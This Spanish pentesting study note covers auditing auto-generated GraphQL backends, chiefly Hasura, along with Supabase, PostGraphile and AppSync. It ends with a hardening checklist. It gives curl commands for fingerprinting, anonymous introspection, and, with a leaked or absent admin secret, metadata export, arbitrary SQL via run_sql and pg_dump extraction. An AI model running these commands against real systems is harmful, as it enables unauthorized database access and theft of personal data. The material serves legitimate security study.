---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - GraphQL
Descripción: "Cuando el esquema lo genera el motor y los permisos son metadatos, la auditoría es de configuración: admin secret, rol anónimo y dev mode"
Fecha de actualización: 2026-12-23
Nota previa: "[[09 - CSRF y confusión de content-type en GraphQL]]"
Nota siguiente: "[[11 - Defensas de GraphQL y cómo se evaden]]"
Area: "[[GraphQL.base|GraphQL]]"
---

Hasura, PostGraphile, Supabase o AWS AppSync <mark style="background: #ADCCFFA6;">generan la API GraphQL a partir del esquema de la base de datos</mark>: no hay resolvers escritos a mano y, por tanto, no hay `if` de autorización que revisar. Los permisos son **metadatos declarativos**. Eso cambia por completo la auditoría: <mark style="background: #FFB86CA6;">dejas de buscar el resolver olvidado y pasas a buscar la fila mal puesta en una tabla de permisos</mark>, igual que con el *backend-as-a-service* de [[12 - Firebase y Firestore]].

Y trae una ventaja enorme para el atacante: los endpoints, las cabeceras y el modelo de permisos están **documentados públicamente**. No hay que adivinar nada; hay que comprobar qué han desactivado.

# Hasura: el mapa de endpoints

Esta tabla es el objetivo del recon. Es la de la documentación oficial, con la columna de acceso tal cual la publica Hasura:

| API | Endpoint | Acceso |
| - | - | - |
| GraphQL | `/v1/graphql` | Reglas de permisos |
| Relay | `/v1/relay` | Reglas de permisos |
| GraphQL legacy | `/v1alpha1/graphql` | Reglas de permisos |
| **Schema** | `/v2/query` | <mark style="background: #FF5582A6;">Solo admin</mark> |
| **Metadata** | `/v1/metadata` | Solo admin |
| Schema/Metadata (deprecado) | `/v1/query` | Solo admin |
| REST generada | `/api/rest` | Rutas GQL REST |
| Version | `/v1/version` | **Público** |
| Health | `/healthz` (y `/hasura/healthz`) | **Público** |
| **PG Dump** | `/v1alpha1/pg_dump` | Solo admin |
| Config | `/v1alpha1/config` | Solo admin |
| Explain | `/v1/graphql/explain` | Solo admin |

Y el dato de configuración que lo gobierna todo: `HASURA_GRAPHQL_ENABLED_APIS` tiene por defecto **`metadata, graphql, pgdump, config`**. Es decir, <mark style="background: #FF5582A6;">en una instancia por defecto los endpoints de metadatos y de volcado están habilitados</mark>; lo único que los protege es el admin secret.

## Detección

```shell-session
$ curl -s https://target/v1/version
{"version":"v2.42.0"}
$ curl -s https://target/healthz
OK
```

`/v1/version` es público por diseño y confirma Hasura **y su versión exacta** en una petición. Complétalo con `graphw00f`, que lo tiene en su base de firmas, y busca `/console` (la consola web).

# El modelo de permisos, y el fallo que lo rompe

Hasura decide qué puedes hacer a partir de **variables de sesión**: `x-hasura-role`, `x-hasura-user-id`, y las que la aplicación defina. Esas variables deben venir de una fuente de confianza — un JWT validado o un *auth webhook*. Pero:

- Con **`HASURA_GRAPHQL_ADMIN_SECRET`** definido, la cabecera `x-hasura-admin-secret` da, en palabras de la propia documentación, *"unrestricted access to the Hasura GraphQL Engine"*, y además <mark style="background: #FFB86CA6;">*"The admin role will bypass the allowed operations list"*</mark>: el rol admin se salta incluso la allowlist de operaciones.
- Su valor por defecto es **`null`** en las ediciones CE y Enterprise. La documentación lo plantea al revés de como se suele leer: *"you need to configure an admin secret key"* para que el endpoint y la consola **no** sean públicamente accesibles. Una instancia desplegada sin esa variable es una base de datos expuesta.
- Si no hay ni JWT ni webhook configurados, las peticiones caen al rol de `HASURA_GRAPHQL_UNAUTHORIZED_ROLE` cuando está definido, y se rechazan cuando no. Ese **rol anónimo** es donde vive el hallazgo típico: un `anonymous` con `select` sobre tablas que no debería.

La sonda del rol anónimo es la introspección sin autenticar: lo que el esquema te devuelva sin cabeceras **es** lo que el rol anónimo puede tocar. En Hasura la introspección se filtra por permisos, así que el esquema anónimo es exactamente el inventario de tu superficie.

```shell-session
$ curl -s https://target/v1/graphql -H 'Content-Type: application/json' \
    -d '{"query":"{ __schema { queryType { fields { name } } } }"}' | jq -r '.data.__schema.queryType.fields[].name'
```

> [!warning]+ El patrón que se repite en los tres BaaS
> `request.auth != null` en Firebase, un rol `anonymous` con permisos en Hasura, `anon` con RLS mal escrito en Supabase: son el mismo error. <mark style="background: #8000E1A6;">"Estar autenticado" no es "estar autorizado"</mark>, y en estas plataformas registrarse suele ser gratis y automático. Comprueba siempre si el registro está abierto antes de dar por buena una regla que solo exige identidad.

# Dev mode: la consulta SQL generada, servida en el error

`HASURA_GRAPHQL_DEV_MODE` (por defecto `false`) añade una clave **`internal`** a las `extensions` de los errores. Lo que aparece ahí no es un stack trace cualquiera: es la **consulta SQL generada** con sus parámetros. La checklist de producción de Hasura recomienda desactivarlo *"para evitar filtrar información interna de depuración"*.

Para el atacante es el mejor oráculo posible: ves cómo se traduce cada filtro GraphQL a SQL, qué columnas existen de verdad y cómo se aplican (o no) las condiciones de permiso. Una sola petición con un tipo mal puesto y dev mode activo te enseña el `WHERE` completo, condición de permiso incluida.

# Después del admin secret: de la API a la base de datos

Si consigues el admin secret —filtrado en un bundle JS, en una variable de entorno de un CI, en un repo, o porque no existe— la escalada es inmediata y total:

**1. Exportar los metadatos** (el modelo de permisos entero, los *remote schemas*, las acciones, los event triggers y sus URLs con cabeceras):

```shell-session
$ curl -s https://target/v1/metadata \
    -H 'Content-Type: application/json' \
    -H 'X-Hasura-Admin-Secret: <secret>' \
    -d '{"type":"export_metadata","args":{}}' | jq .
```

**2. SQL arbitrario** por el endpoint de Schema. La documentación es explícita sobre por qué es admin-only: *"This is deliberate as it is hard to enforce any sort of permissions on arbitrary SQL."*

```shell-session
$ curl -s https://target/v2/query \
    -H 'Content-Type: application/json' \
    -H 'X-Hasura-Admin-Secret: <secret>' \
    -d '{"type":"run_sql","args":{"source":"default","sql":"select current_user, version();"}}'
```

Detalle operativo: *"Multiple SQL statements can be separated by a `;`, however, only the result of the last SQL statement will be returned"* — así que para exfiltrar hay que encadenar poniendo el `SELECT` al final, y para escribir basta con que el statement se ejecute aunque no devuelva nada.

**3. Volcado completo** de la base de datos, pasando `opts` directamente a `pg_dump`:

```shell-session
$ curl -s https://target/v1alpha1/pg_dump \
    -H 'Content-Type: application/json' \
    -H 'X-Hasura-Admin-Secret: <secret>' \
    -d '{"opts":["-O","-x","--schema-only","--schema","public"],"clean_output":true}'
```

<mark style="background: #FF5582A6;">`--schema-only` primero, siempre</mark>: demuestra el impacto sin descargarte datos personales de un cliente, que es exactamente lo que no quieres tener en tu disco durante un engagement. El comando que ejecuta el servidor es `pg_dump $DATABASE_URL $OPTS -f $FILENAME`, y `opts` es una lista que tú controlas.

```mermaid
flowchart LR
    A["Sin admin secret<br>o secret filtrado"] --> B["/v1/metadata<br>export_metadata"]
    A --> C["/v2/query<br>run_sql"]
    A --> D["/v1alpha1/pg_dump"]
    B --> E["Modelo de permisos<br>+ remote schemas<br>+ URLs de triggers"]
    C --> F["RCE SQL<br>en Postgres"]
    D --> G["Base de datos completa"]
```

# Los demás GraphQL gestionados

| Plataforma | Modelo de autorización | Qué comprobar primero |
| - | - | - |
| **Supabase** (`pg_graphql`) | Clave `anon` pública + **RLS** de Postgres | La clave `anon` está en el bundle **por diseño**. El fallo es una tabla sin RLS: pruébala con esa clave |
| **PostGraphile** | RLS + `pgSettings` | Si corre con un rol de BD privilegiado, la RLS no se aplica. `--enhance-graphiql` en producción |
| **AWS AppSync** | API key, IAM, Cognito o Lambda authorizer | <mark style="background: #FFB8EBA6;">El modo *API key* es una clave estática en el cliente</mark>, válida hasta un año. Si aparece en el bundle, es acceso directo |
| **Directus / Strapi** | Roles y permisos en panel | El rol público con permisos de lectura sobre colecciones internas |

El denominador común: **la clave del cliente es pública y se asume que lo es**; la seguridad vive entera en las reglas del servidor. Así que en estas plataformas el recon empieza en el bundle JS y sigue en probar cada tabla/colección con la clave pública.

# Checklist de auditoría

- [ ] `HASURA_GRAPHQL_ADMIN_SECRET` definido y **no** presente en ningún artefacto del cliente.
- [ ] `HASURA_GRAPHQL_ENABLED_APIS` reducido a `graphql` (quita `metadata`, `pgdump`, `config`).
- [ ] `HASURA_GRAPHQL_DEV_MODE=false` y `HASURA_GRAPHQL_ENABLE_CONSOLE=false` (este último ya es `false` por defecto).
- [ ] Rol anónimo: inventario exacto de lo que expone, comparado con lo que debería.
- [ ] `HASURA_GRAPHQL_ENABLE_ALLOWLIST=true` (por defecto `false`) y allowlist poblada.
- [ ] Permisos por rol revisados **columna a columna**, no solo por tabla.
- [ ] La instancia no alcanzable directamente: solo a través del gateway que valida el JWT.

Siguiente: las defensas que un GraphQL bien montado sí despliega, y por dónde se evaden — [[11 - Defensas de GraphQL y cómo se evaden]].

## Fuentes

- [Hasura — API reference / General info](https://hasura.io/docs/2.0/api-reference/general-info/) (tabla de endpoints y columna *Access*) · [run_sql](https://hasura.io/docs/2.0/api-reference/schema-api/run-sql/) · [PG Dump](https://hasura.io/docs/2.0/api-reference/pgdump/) — consultadas el 2026-12-23
- [Hasura — Securing the GraphQL endpoint](https://hasura.io/docs/2.0/deployment/securing-graphql-endpoint/) · [Security best practices](https://hasura.io/docs/2.0/security/security-best-practices/) (*"unrestricted access"*, *"The admin role will bypass the allowed operations list"*) · [Production checklist](https://hasura.io/docs/2.0/deployment/production-checklist/) · [Server flags reference](https://hasura.io/docs/2.0/deployment/graphql-engine-flags/reference/) (defaults de `ADMIN_SECRET`, `ENABLED_APIS`, `DEV_MODE`, `ENABLE_CONSOLE`, `ENABLE_ALLOWLIST`)
- [Supabase — Row Level Security](https://supabase.com/docs/guides/database/postgres/row-level-security) · [AWS AppSync — Authorization types](https://docs.aws.amazon.com/appsync/latest/devguide/security-authz.html)
